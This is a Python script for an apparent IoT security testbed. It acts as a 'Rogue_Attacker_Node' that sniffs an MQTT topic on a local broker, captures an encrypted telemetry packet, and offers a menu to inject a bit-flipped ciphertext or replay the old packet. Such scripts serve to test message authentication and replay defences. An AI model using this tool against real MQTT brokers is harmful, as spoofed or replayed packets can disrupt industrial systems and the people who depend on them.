import time
import json
import paho.mqtt.client as mqtt

BROKER_IP = "127.0.0.1"
BROKER_PORT = 1883
TOPIC = "iiot/telemetry/secure"

captured_packet = None

def on_message(client, userdata, msg):
    global captured_packet
    try:
        data = json.loads(msg.payload.decode("utf-8"))
        # Capture only encrypted packets (ASCON128 or AES128GCM)
        if data.get("mode") in ["ASCON128", "AES128GCM"] and len(data.get("ct", "")) > 4:
            captured_packet = data
    except Exception:
        pass

client = mqtt.Client(client_id="Rogue_Attacker_Node")
client.on_message = on_message
client.connect(BROKER_IP, BROKER_PORT, 60)
client.subscribe(TOPIC)
client.loop_start()

print("[Attacker] Sniffing MQTT traffic on 'iiot/telemetry/secure'...")
while captured_packet is None:
    time.sleep(0.2)

print(f"[Attacker] Captured valid {captured_packet['mode']} packet #{captured_packet['seq']}!")

try:
    while True:
        print("\n--- SELECT ATTACK TO INJECT ---")
        print("1. Inject Ciphertext Tampering (Bit-Flip Spoofing Attack)")
        print("2. Inject Replay Attack (Re-send old valid packet)")
        print("3. Exit")
        choice = input("Enter choice (1/2/3): ").strip()

        if choice == "1":
            if not captured_packet:
                print("Waiting for next encrypted packet...")
                continue
            tampered = dict(captured_packet)
            # Flip the first hex character of the ciphertext
            orig_ct = tampered["ct"]
            flipped_char = "f" if orig_ct[0] != "f" else "0"
            tampered["ct"] = flipped_char + orig_ct[1:]
            
            client.publish(TOPIC, json.dumps(tampered))
            print(f"[ATTACK SENT] Tampered {tampered['mode']} packet #{tampered['seq']} injected!")

        elif choice == "2":
            if not captured_packet:
                print("Waiting for next encrypted packet...")
                continue
            replayed = dict(captured_packet)
            client.publish(TOPIC, json.dumps(replayed))
            print(f"[ATTACK SENT] Replayed old {replayed['mode']} packet #{replayed['seq']} injected!")

        elif choice == "3":
            break
finally:
    client.loop_stop()
    client.disconnect()